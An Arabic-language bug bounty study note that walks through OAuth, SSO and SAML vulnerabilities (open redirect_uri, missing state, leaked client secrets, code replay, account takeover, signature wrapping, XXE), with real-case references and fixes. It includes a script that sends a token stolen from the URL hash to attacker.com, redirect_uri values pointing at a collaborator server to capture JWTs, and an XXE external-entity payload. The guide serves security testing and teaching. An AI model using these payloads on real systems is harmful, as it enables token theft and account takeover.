> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[03-authentication-workflow/README|🔐 المصادقة والجلسات]] / [[03-authentication-workflow/05-oauth-sso-and-jwt/README|📁 05-oauth-sso-and-jwt]]

---

## الدليل العملي لصيد ثغرات OAuth و SSO خطوة بخطوة

بعد رحلتنا مع 2FA، نصل إلى ثغرات OAuth و SSO. هذه الثغرات غالباً ما تكون الأعلى مكافأة لأنها تتحكم في عملية المصادقة بالكامل. تخيل أنك تمكنت من اختراق SSO الخاص بشركة بأكملها! سأشرح كل ثغرة بطلبات حقيقية وخطوات عملية.

---

### **1. Redirect URI مفتوح (Open Redirect)**

#### ما الذي يحدث؟
هذه من أكثر ثغرات OAuth شيوعاً وخطورة. عندما يكون `redirect_uri` غير مُتحقق منه بشكل صحيح، يمكن للمهاجم تغييره إلى موقع يتحكم به وسرقة التوكنات.

#### مثال حقيقي من Bug Bounty (InfoSec Write-ups) :
باحث اكتشف ثغرة في تطبيق يتكون من:
- `app.domain.com` (التطبيق الرئيسي)
- `support.domain.com` (بوابة الدعم)

عند النقر على زر "Support Ticket"، كان يتم إرسال طلب OAuth:
```http
GET /account/freshworks/jwt/customer?
response_type=id_token&
client_id=3128979333002483118&
scope=openid%20email%20profile&
state=fwst_b0c44dcc410cb7fb50b19893d&
redirect_uri=https://support.domain.com/callback
```

#### في Burp Suite:
1. اعترض الطلب وغيّر `redirect_uri` إلى `https://google.com`:
```http
redirect_uri=https://google.com
```

2. النتيجة؟ التطبيق أظهر صفحة "Login Successful!" مع زر يعيد التوجيه إلى Google. هذا يؤكد وجود الثغرة.

#### استغلال الثغرة باستخدام Burp Collaborator:
1. استبدل `redirect_uri` بخادم Collaborator:
```http
redirect_uri=https://1aciyh2llknkrci6hdujaj5twznndb2.oastify.com
```

2. أرسل الطلب. في Collaborator، ستظهر تفاعلات DNS و HTTP تعرض JWT token:
```
GET /?id_token=eyJzdG1iOiJ5UzI1NiI5...eyJ5dmMuY29t&
client_id=3128979333002483118&
state=fwst_b0c44dcc410cb7fb50b19893d
```

3. **النتيجة:** JWT بالكامل يُسرق ويرسل لخادم المهاجم!

#### لماذا تنجح هذه الثغرة؟
- لا يوجد التحقق من `redirect_uri` (يقبل أي نطاق خارجي)
- JWT في URL (التوكنات الحساسة مكشوفة)
- لا يوجد التحقق من Origin

#### سيناريوهات الهجوم:
1. **حملة تصيد مستهدفة:** إرسال بريد إلكتروني مزيف برابط OAuth خبيث
2. **حصاد جماعي للتوكنات:** نشر الرابط في منتديات أو وسائل التواصل
3. **اختراق بريد الشركة:** استهداف موظفين للحصول على حسابات مؤسسية


### **2. State Parameter ضعيف أو غير موجود**

#### ما الذي يحدث؟
`state` parameter هو حماية ضد CSRF في OAuth. يجب أن يكون:
- عشوائياً (غير قابل للتخمين)
- مرتبطاً بجلسة المستخدم الحالية
- يُستخدم مرة واحدة فقط

#### مثال حقيقي من CVE-2026-25221 (PolarLearn) :
في PolarLearn، كان تنفيذ OAuth لمزودي GitHub و Google يفتقر إلى التحقق من `state` parameter. هذا يسمح بـ **Login CSRF**.

#### التأثير (CVSS 2.3) :
المهاجم يمكنه:
1. بدء جلسة مصادقة مسبقاً (pre-authenticate a session)
2. خداع الضحية لتسجيل الدخول إلى حساب المهاجم
3. أي بيانات يدخلها الضحية أو تقدم أكاديمي يخزن على حساب المهاجم، مما يؤدي إلى فقدان البيانات للضحية وتسريب المعلومات للمهاجم.

#### كيف تختبر في Burp Suite:
1. ابدأ عملية تسجيل الدخول عبر OAuth
2. اعترض الطلب ولاحظ قيمة `state`
3. أعد استخدام نفس `state` في متصفح آخر (أو بعد إنهاء الجلسة)
4. إذا نجح، هذا يعني أن `state` غير مرتبط بالجلسة الأصلية


### **3. CSRF في OAuth (بدون State)**

#### ما الذي يحدث؟
نفس النقطة السابقة، لكن التركيز هنا على هجوم CSRF المباشر.

#### مثال حقيقي من RAGFlow (Issue #8440) :
في RAGFlow، نقطة `/v1/user/github_callback` القديمة كانت تعالج `code` parameter بدون التحقق من `state`. هذا يسمح للمهاجمين بتنفيذ هجمات CSRF ضد المستخدمين.

#### تحليل Source-Sink:
- **Source:** GET parameter `code` في الطلب
- **Sink:** يتم تمرير الكود إلى GitHub OAuth API بدون تحقق

#### كيف تختبر:
```bash
# النقطة الضعيفة (بدون state)
curl -v "http://localhost/v1/user/github_callback?code=fake_oauth_code"
# النقطة الآمنة (مع state)
curl -v "http://localhost/v1/user/oauth/callback/github?code=fake_oauth_code"
```


### **4. Client Secret مكشوف في الكود الأمامي**

#### ما الذي يحدث؟
`client_secret` هو كلمة مرور تطبيقك لدى مزود OAuth. إذا كان موجوداً في الكود الأمامي (JavaScript، ملفات التكوين، Docker Compose)، يمكن لأي شخص سرقته.

#### مثال حقيقي من GitGuardian Blog :
في أكتوبر 2025، ثغرة حرجة (CVE-2025-59363) في OneLogin عرضت `client_secret` لكل تطبيق OIDC في المستأجرين المتأثرين.

#### أين تبحث عن Client Secrets:
- ملفات `docker-compose.yml` في source control
- متغيرات hardcoded في frontend JavaScript bundles (ظاهرة عبر View Source)
- متغيرات بيئة غير مشفرة في CI/CD logs

#### في Burp Suite / Browser DevTools:
1. افتح Developer Tools → Sources
2. ابحث عن كلمات مثل:
   - `client_secret`
   - `clientSecret`
   - `sk_live_` (أنماط Stripe)
   - `GOCSPX-` (أنماط Google)
3. إذا وجدت، هذه ثغرة

#### الحل (غير قابل للتفاوض للإنتاج):
- **Native Mobile Apps / SPA:** استخدم PKCE (يلغي الحاجة لـ Client Secret)
- **Server-side Apps:** خزن Client Secrets في secrets manager (HashiCorp Vault, AWS Secrets Manager)
- افحص مستودعاتك باستخدام GitGuardian


### **5. Client Secret يمكن تخمينه**

#### ما الذي يحدث؟
إذا كان `client_secret` نمطياً (مثل `secret123`، `client_secret`، أو يعتمد على `client_id`)، يمكن تخمينه.

#### كيف تختبر:
1. احصل على `client_id` من الطلب
2. جرب تخمين `client_secret`:
   - نفس `client_id`
   - `secret` + `client_id`
   - `client_secret`
   - قيم شائعة من wordlists


### **6. Access Token في URL**

#### ما الذي يحدث؟
هذا من أخطر الثغرات. التوكن في URL يعني أنه يُسجل في:
- سجل المتصفح (Browser History)
- سجلات الخادم (Server Logs)
- رأس Referer عند الانتقال لموقع آخر

#### مثال حقيقي من Bounty Security :
في ثغرة OAuth Open Redirect، الباحث واجه مشكلة: التوكن كان بعد hashtag (`#`)، والمتصفحات لا ترسل ما بعد hashtag. الحل كان استخدام JavaScript لاستخراجه.

#### كيف تختبر:
1. افحص URL بعد إعادة التوجيه من OAuth
2. إذا رأيت `?token=` أو `#token=` أو `?id_token=`، هذه ثغرة

#### سيناريو متقدم: تجاوز hashtag 
إذا كان التوكن بعد `#`، يمكنك استخدام كود JavaScript لسرقته:
```html
<script>
// كود لاستخراج التوكن من hashtag
const token = window.location.hash.substring(1);
fetch('https://attacker.com/steal?token=' + token);
</script>
```


### **7. Access Token في Referer Header**

#### ما الذي يحدث؟
عند الانتقال من صفحة تحتوي على توكن في URL إلى موقع آخر، المتصفح يرسل الـ Referer header الذي قد يحتوي على التوكن.

#### كيف تختبر:
1. أنشئ صفحة HTML بسيطة تحتوي على رابط لموقعك:
```html
<a href="https://evil.com">Click me</a>
```
2. افتحها بعد تسجيل الدخول عبر OAuth
3. افحص logs خادمك - إذا رأيت التوكن في Referer، الثغرة مؤكدة


### **8. إعادة استخدام Authorization Code**

#### ما الذي يحدث؟
Authorization code يجب أن يُستخدم مرة واحدة فقط. إذا كان يمكن استخدامه مرتين، هذه ثغرة.

#### في Burp Suite:
1. اعترض طلب تبادل authorization code
2. أرسل الطلب مرة، ثم مرة أخرى
3. إذا نجح في المرتين، هذه ثغرة

#### مثال حقيقي من Ping Identity :
"Single-use authorization codes prevent attackers from replaying intercepted codes."


### **9. Authorization Code طويل الصلاحية**

#### ما الذي يحدث؟
Authorization code يجب أن تكون قصيرة العمر (ثواني). إذا بقيت صالحة لدقائق أو ساعات، يمكن إعادة استخدامها لاحقاً.

#### كيف تختبر:
1. احصل على authorization code
2. انتظر 10 دقائق
3. استخدم نفس الكود
4. إذا نجح، الصلاحية طويلة جداً


### **10. ربط حساب OAuth بحساب موجود بدون كلمة مرور (Account Takeover)**

#### ما الذي يحدث؟
عند تسجيل الدخول عبر OAuth، بعض التطبيقات تربط الحساب تلقائياً إذا كان البريد الإلكتروني مطابقاً، بدون التحقق من ملكية الحساب.

#### مثال حقيقي من GitLab Advisory (omniauth-microsoft_graph) :
في omniauth-microsoft_graph قبل الإصدار 2.0.0، لم يكن يتم التحقق من شرعية `email` attribute للمستخدم، ولا يوجد خيار للتحقق منه. هذا يجعل النظام عرضة لـ nOAuth misconfiguration عندما يُستخدم البريد كمعرّف موثوق.

#### كيف تختبر:
1. أنشئ حساباً على OAuth provider بنفس بريد الضحية
2. استخدم هذا الحساب لتسجيل الدخول عبر OAuth في التطبيق المستهدف
3. إذا تم ربط الحساب بدون كلمة مرور، هذه ثغرة Account Takeover


### **11. تسجيل الدخول عبر OAuth مع بريد غير موثوق**

#### ما الذي يحدث؟
إذا كان البريد الإلكتروني في التوكن غير موثوق (غير verified)، يمكن للمهاجم استخدام أي بريد.

#### مثال حقيقي من Ping Identity :
"Ensure that the data is accurate and verified when mapping user attributes into tokens (such as email, phone, and roles)... include email addresses in tokens only after they have been verified through a trusted process."

#### كيف تختبر:
1. أنشئ حساب OAuth ببريد غير مؤكد (غير verified)
2. استخدمه لتسجيل الدخول
3. إذا تم قبوله، هذه ثغرة


### **12. تسجيل الدخول عبر OAuth مع نطاق بريد غير صحيح**

#### ما الذي يحدث؟
إذا كان التطبيق يقبل أي بريد من أي نطاق، يمكن للمهاجم استخدام بريد خاص بشركة (مثل `admin@company.com`) من حساب OAuth شخصي.

#### كيف تختبر:
1. أنشئ حساب Google عادي (Gmail)
2. حاول تسجيل الدخول به في تطبيق شركة
3. إذا تم قبوله، هذا يعني أن التحقق من النطاق غير مفعل


### **13. تجاوز التحقق من البريد في OAuth**

هذا مشابه للنقطة 11، لكن قد تكون هناك طرق متعددة لتجاوز التحقق.


### **14. SAML Signature Wrapping**

#### ما الذي يحدث؟
هذه ثغرة معقدة تحدث عندما يستخدم التطبيق بارسرين مختلفين للـ XML، مما يسمح بالالتفاف على التوقيع.

#### مثال حقيقي من GHSA-9V8J-X534-2FX3 (Ruby-saml) :
في ruby-saml حتى الإصدار 1.12.4، هناك ثغرة في التحقق من التوقيع بسبب **Parser Differential**. ReXML و Nokogiri يفسران XML بشكل مختلف، مما يسمح ببناء هياكل وثائق مختلفة تماماً من نفس المدخلات XML.

#### التأثير (CVSS 4.0 = 9.3 CRITICAL) :
المهاجم يمكنه تنفيذ **Signature Wrapping attack** وتجاوز المصادقة بالكامل.

#### كيف تعمل:
1. المهاجم يعدل XML بإضافة عناصر جديدة
2. التوقيع يشير إلى العنصر الأصلي (صحيح)
3. الخادم يقرأ العنصر المعدّل ويتجاهل الأصلي
4. التوقيع يبدو صحيحاً، لكن المحتوى المقروء معدّل


### **15. SAML مع توقيع اختياري**

#### ما الذي يحدث؟
إذا كان التوقيع اختيارياً (optional)، يمكن للمهاجم إرسال رسالة SAML بدون توقيع.

#### كيف تختبر:
1. اعترض رسالة SAML
2. احذف عنصر `<Signature>` بالكامل
3. أرسل الرسالة
4. إذا نجحت، هذه ثغرة


### **16. SAML مع XML External Entity (XXE)**

#### مثال حقيقي من Intruder Research (Oracle Commerce Cloud) :
باحث اكتشف ثغرة XXE في SAML login flow لـ Oracle Commerce Cloud. سمحت بإجراء SSRF عبر external DTD.

#### الخطوات العملية:
1. استخدم `httpx` لاكتشاف SAML flows:
```bash
cat active | httpx -silent -stats -fr | grep -iE "oauth|saml|redirect_uri|client"
```

2. حدد SAML consumption endpoints. في هذه الحالة:
   - `/SAML/post` (الرئيسي، كان آمناً)
   - `/ccstore/v1/login` (الثانوي، كان ضعيفاً)

3. استخدم SAML Raider في Burp لتنسيق رسائل SAML

4. حقن XXE payload في بداية XML فوق الرسالة الموقعة:
```xml
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://[COLLABORATOR_SERVER]/xxe">
  %xxe;
]>
```

5. النتيجة: تلقيت callback على Burp Collaborator، مؤكداً أن XML parser يحاول تحميل external DTD

6. رغم أن التطبيق أعاد "401 Unauthorized"، الطلب لخادم Collaborator يؤكد XXE ناجح.

#### التأثير:
XXE أدى إلى **blind SSRF**. قد لا يبدو خطيراً، لكن يمكن تصعيده باستخدام تقنيات من Assetnote's blind-ssrf-chains.


### **17. ثغرات إضافية من GitGuardian Blog **

#### Confused Deputy Attack (JWT Audience Validation)
إذا لم تتحقق من `aud` claim في ID Token، يمكن للمهاجم استخدام توكن من تطبيق آخر (ربما يتحكم به) مع نفس IdP.

#### التحقق الصحيح من ID Token:
- **Signature Verification:** هل التوكن موقع من IdP؟
- **Issuer (iss) Check:** هل جاء من IdP المتوقع؟
- **Audience (aud) Check:** هل `aud` يطابق `client_id` الخاص بتطبيقك؟ (الأهم)
- **Expiration (exp) Check:** هل التوكن لا يزال صالحاً؟

#### مثال Authlib (Python):
```python
claims_options = {
    "iss": {"essential": True, "value": "https://idp.example.com"},
    "aud": {"essential": True, "value": "app-client-a"}  # client_id الخاص بك
}
jwt_validator = JsonWebToken(["ES256"])
claims = jwt_validator.decode(token, jwk, claims_options=claims_options)
claims.validate()
```

#### Non-Human Identities (NHIs) Risks:
في Workload Identity Federation (مثل GitHub Actions مع AWS)، **Trust Policy** هي السر الجديد. سياسة ضعيفة مثل:
```
Allow if sub LIKE "repo:my-org/*"
```
تسمح لأي workflow في المؤسسة (حتى على فروع اختبار غير آمنة أو forks) بالوصول إلى production credentials.


### **قائمة مرجعية سريعة للاختبار**

| الثغرة | الاختبار السريع |
|--------|-----------------|
| Open Redirect | غيّر `redirect_uri` إلى موقعك |
| Missing State | احذف `state` أو أعد استخدامه |
| CSRF في OAuth | أرسل طلب callback بدون state |
| Client Secret مكشوف | ابحث في JavaScript وملفات التكوين |
| Client Secret ضعيف | جرب `secret` + `client_id` |
| Token في URL | افحص الرابط بعد إعادة التوجيه |
| Token في Referer | اختبر تسريب التوكن عبر رابط خارجي |
| Authorization Code Replay | استخدم نفس الكود مرتين |
| Code طويل الصلاحية | انتظر 10 دقائق واستخدم نفس الكود |
| Account Takeover عبر OAuth | جرب ربط حساب OAuth بحساب موجود |
| SAML Signature Wrapping | أضف عناصر جديدة للـ XML |
| SAML بدون توقيع | احذف التوقيع بالكامل |
| XXE في SAML | حقن XXE payload في بداية XML |
| JWT Audience Check | هل يتحقق الخادم من `aud` claim؟ |


### **المراجع المهمة من التقارير الحقيقية**

| المصدر | الثغرة |
|--------|--------|
| **InfoSec Write-ups**  | Open Redirect + JWT Theft عبر Burp Collaborator |
| **CVE-2026-25221**  | Missing state parameter → Login CSRF (CVSS 2.3) |
| **RAGFlow #8440**  | CSRF في OAuth callback القديم |
| **GitGuardian Blog**  | Client Secret leaks, JWT audience validation, NHIs |
| **GHSA-9V8J-X534-2FX3**  | SAML Signature Wrapping (Parser Differential) |
| **Intruder Research**  | XXE في SAML → SSRF |
| **Bounty Security**  | Open Redirect + JavaScript لسرقة التوكن من hashtag |
| **Ping Identity**  | OAuth/OIDC attack prevention |
| **GitLab Advisory**  | Email غير موثوق في OAuth → Account Takeover |

---

هذا يكمل ثغرات OAuth و SSO. بهذا نكون قد غطينا جميع أنواع ثغرات المصادقة وإدارة الجلسات في برامج Bug Bounty.